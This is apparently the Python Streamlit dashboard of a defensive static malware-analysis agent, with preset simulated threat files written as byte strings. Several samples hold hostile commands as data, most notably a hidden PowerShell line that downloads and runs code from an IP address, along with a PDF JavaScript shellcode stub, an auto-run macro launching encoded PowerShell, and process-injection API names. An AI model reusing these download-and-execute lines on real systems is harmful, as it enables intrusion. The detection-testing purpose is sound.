import json
import streamlit as st
import pandas as pd
import plotly.graph_objects as go
from core.orchestrator import AIOrchestrator

st.set_page_config(
    page_title="ERI File Security Agent - Malware & Threat Investigator",
    page_icon="🛡️",
    layout="wide"
)

st.markdown("""
<style>
    .main { background-color: #080c14; color: #f1f5f9; }
    .trace-card { background-color: #0b1329; border-left: 4px solid #38bdf8; padding: 12px; margin-bottom: 12px; border-radius: 6px; font-family: monospace; font-size: 13px; }
    .soar-card { background-color: #141f17; border-left: 4px solid #22c55e; padding: 10px; margin-bottom: 8px; border-radius: 6px; font-family: monospace; }
    .intel-box { background-color: #1a162b; border: 1px solid #6366f1; padding: 12px; border-radius: 8px; margin-bottom: 10px; }
    .finding-card { background-color: #111827; border: 1px solid #374151; padding: 10px; border-radius: 6px; margin-bottom: 8px; font-family: monospace; font-size: 12px; }
    .badge-critical { color: #f87171; font-weight: bold; }
    .badge-high { color: #fb923c; font-weight: bold; }
    .badge-medium { color: #facc15; font-weight: bold; }
    .badge-low { color: #34d399; font-weight: bold; }
</style>
""", unsafe_allow_html=True)

st.sidebar.title("⚔️ Attack Arena & Ingestion")
st.sidebar.markdown("**Supported Formats:** `.exe` `.pdf` `.docx` `.zip` `.jpg` `.png` `.mp4` `.mp3` `.ps1`")

uploaded_file = st.sidebar.file_uploader(
    "Upload Custom File (Untrusted Artifact):", 
    type=None
)

attack_type = None
if uploaded_file is None:
    attack_type = st.sidebar.selectbox(
        "Or Select Preset Threat Scenario to Simulate:",
        [
            "🔥 Scenario 1: Multi-Stage PE Ransomware (APT29 / Cobalt Strike .exe)",
            "📄 Scenario 2: Malicious PDF with Embedded JavaScript Exploit (.pdf)",
            "📝 Scenario 3: Weaponized Office Document with AutoOpen Macro (.docx)",
            "⚡ Scenario 4: Fileless Obfuscated PowerShell Dropper (.ps1)",
            "📦 Scenario 5: Double-Extension Masqueraded ZIP Archive (.zip)",
            "🖼️ Scenario 6: PNG Image with Appended Steganographic Payload (.png)",
            "🎬 Scenario 7: MP4 Media Container with Embedded Shellcode (.mp4)",
            "🎵 Scenario 8: MP3 Audio with ID3 Injection & Win32 APIs (.mp3)"
        ]
    )

st.title("🛡️ ERI Universal File Security & Forensic Analysis Agent")
st.caption("Evidence-based Risk Intelligence (ERI) • Zero-Execution Static Forensics • Bayesian Threat Reasoning")

if st.button("🚀 UNLEASH FILE SECURITY INVESTIGATION AGENT", type="primary"):
    orchestrator = AIOrchestrator()
    
    # Handle Uploaded File or Preset Simulation
    if uploaded_file is not None:
        file_name = uploaded_file.name
        file_bytes = uploaded_file.read()
        scenario_label = f"Custom Upload: {file_name}"
    else:
        scenario_label = attack_type
        if ".pdf" in attack_type:
            file_name = "malicious_invoice_exploit.pdf"
            file_bytes = b"%PDF-1.5 /JavaScript << /JS (eval(unescape('%u9090...'))) >> /OpenAction /Launch"
        elif ".docx" in attack_type:
            file_name = "quarterly_earnings_macro.docx"
            file_bytes = b"PK\x03\x04 Sub AutoOpen() Shell('powershell.exe -enc ...') End Sub WScript.Shell"
        elif ".ps1" in attack_type:
            file_name = "stager_amsi_bypass.ps1"
            file_bytes = b"powershell -w hidden -enc JABjAGwAYQBzAHMA... IEX (New-Object Net.WebClient).DownloadString('http://194.87.139.12/s2') AmsiUtils"
        elif ".zip" in attack_type:
            file_name = "urgent_invoice_pack.zip"
            file_bytes = b"PK\x03\x04" + b"invoice_document.pdf.exe" + b"\x00" * 300
        elif ".png" in attack_type:
            file_name = "invoice_scan.png"
            file_bytes = b"\x89PNG\r\n\x1a\n" + b"\x00" * 20 + b"IEND\xaeB`\x82" + b"powershell.exe -w hidden -enc JABj..." + b"\x00" * 60
        elif ".mp4" in attack_type:
            file_name = "presentation_video.mp4"
            file_bytes = b"\x00\x00\x00\x18ftypmp42\x00\x00\x00\x00isommp42" + b"powershell.exe -enc ... MZ\x90\x00\x03" + b"\x00" * 200
        elif ".mp3" in attack_type:
            file_name = "voicemail.mp3"
            file_bytes = b"ID3\x04\x00\x00\x00\x00\x00#powershell http://185.220.101.5 VirtualAllocEx CreateRemoteThread" + b"\x00" * 200
        else:
            file_name = "ransomware_stager.exe"
            file_bytes = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00" + b"\x00" * 500

    with st.spinner(f"AI Agent Investigating '{file_name}' using Zero-Execution Static Forensics..."):
        res = orchestrator.run_investigation(file_name, file_bytes, attack_scenario=scenario_label)

    st.markdown("---")
    m1, m2, m3, m4, m5 = st.columns(5)
    m1.metric("Investigated Artifact", res["file_name"])
    m2.metric("Engine Dispatched", f"{res['format_analyzed']} Engine", delta="Auto-Routed")
    
    score = res["risk_score"]
    v_color = "inverse" if score > 70 else ("off" if score < 40 else "normal")
    m3.metric("Investigation Verdict", res["verdict"], delta=f"{score}% Threat Probability", delta_color=v_color)
    m4.metric("Threat Intel Score", f"{res['intel']['virustotal']['detected']}/94", delta=res['intel']['virustotal']['status'])
    m5.metric("SOAR Containment", f"{len(res['soar'])} Actions", delta="RECOMMENDED" if score >= 75 else "NORMAL")

    col_left, col_right = st.columns([1.15, 1])

    with col_left:
        st.subheader("🧠 ReAct Agent Investigation Trace")
        for t in res["trace"]:
            st.markdown(f"""
            <div class="trace-card">
                <span style="color:#38bdf8; font-weight:bold;">[{t['timestamp']}] {t['phase']}</span><br>
                <span style="color:#94a3b8;"><b>🧠 Thought:</b> {t['thought']}</span><br>
                <span style="color:#f59e0b;"><b>⚡ Action:</b> <code>{t['action']}</code></span><br>
                <span style="color:#10b981;"><b>👁️ Observation:</b> {t['observation']}</span>
            </div>
            """, unsafe_allow_html=True)

        st.subheader("🔍 Structured Forensic Evidence Findings")
        if res.get("findings"):
            for f in res["findings"]:
                sev = f.get("severity", "LOW")
                badge_class = f"badge-{sev.lower()}"
                st.markdown(f"""
                <div class="finding-card">
                    <span class="{badge_class}">[{sev}]</span> <b>{f.get('category')}</b>: {f.get('description')}<br>
                    <span style="color:#9ca3af;">Evidence: <code>{f.get('evidence')}</code> | MITRE: <i>{f.get('mitre', 'N/A')}</i></span>
                </div>
                """, unsafe_allow_html=True)
        else:
            st.markdown("🟢 *No suspicious forensic anomalies or exploit indicators detected.*")

        st.subheader("🔬 CAPE Sandbox Behavioral Execution Telemetry (Simulated)")
        st.caption("ℹ️ *Safe static-only policy enforced: dynamic detonation traces are simulated.*")
        for proc in res["sandbox"]["process_tree"]:
            st.markdown(f"- 🔴 **PID {proc['pid']}** ({proc['process']}) $\\rightarrow$ *{proc['action']}*")
        if res["sandbox"]["network_activity"]:
            for net in res["sandbox"]["network_activity"]:
                st.markdown(f"- 🛰️ {net['protocol']} $\\rightarrow$ {net['dest']} | Status: **{net['status']}** | Payload: *{net['payload']}*")

    with col_right:
        st.subheader("📊 Bayesian Threat Reasoning")
        bar_color = "#ef4444" if score > 70 else ("#22c55e" if score < 40 else "#eab308")
        fig = go.Figure(go.Indicator(
            mode="gauge+number",
            value=res['bayesian']['posterior_probability'],
            title={'text': "P(Malicious | Evidence) %"},
            gauge={
                'axis': {'range': [0, 100]},
                'bar': {'color': bar_color},
                'steps': [{'range': [0, 40], 'color': "#14532d"}, {'range': [75, 100], 'color': "#7f1d1d"}]
            }
        ))
        fig.update_layout(height=200, margin=dict(l=10, r=10, t=30, b=10), paper_bgcolor="rgba(0,0,0,0)", font={'color': "white"})
        st.plotly_chart(fig, use_container_width=True)

        if res["bayesian"]["evidence_breakdown"]:
            st.dataframe(pd.DataFrame(res["bayesian"]["evidence_breakdown"]), use_container_width=True)

        st.subheader("🌐 Global Threat Intelligence Feeds (Offline Simulation)")
        st.markdown(f"""
        <div class="intel-box">
            <b>🛡️ VirusTotal:</b> {res['intel']['virustotal']['score_text']}<br>
            <b>🦅 AlienVault OTX:</b> {res['intel']['alienvault_otx']['adversary']}<br>
            <b>🚨 AbuseIPDB:</b> {res['intel']['abuseipdb']['country']}
        </div>
        """, unsafe_allow_html=True)

        st.subheader("🤖 Automated SOAR Response Actions")
        for act in res["soar"]:
            st.markdown(f"<div class='soar-card'><b>{act['step']}</b>: {act['action']}<br><span style='color:#22c55e;'>Status: {act['status']}</span></div>", unsafe_allow_html=True)

        with st.expander("📦 View ERI Standard JSON Security Event Payload"):
            if "eri_event" in res:
                st.json(res["eri_event"].model_dump())

    st.success("✅ Evidence-based Forensic Investigation Completed Successfully!")
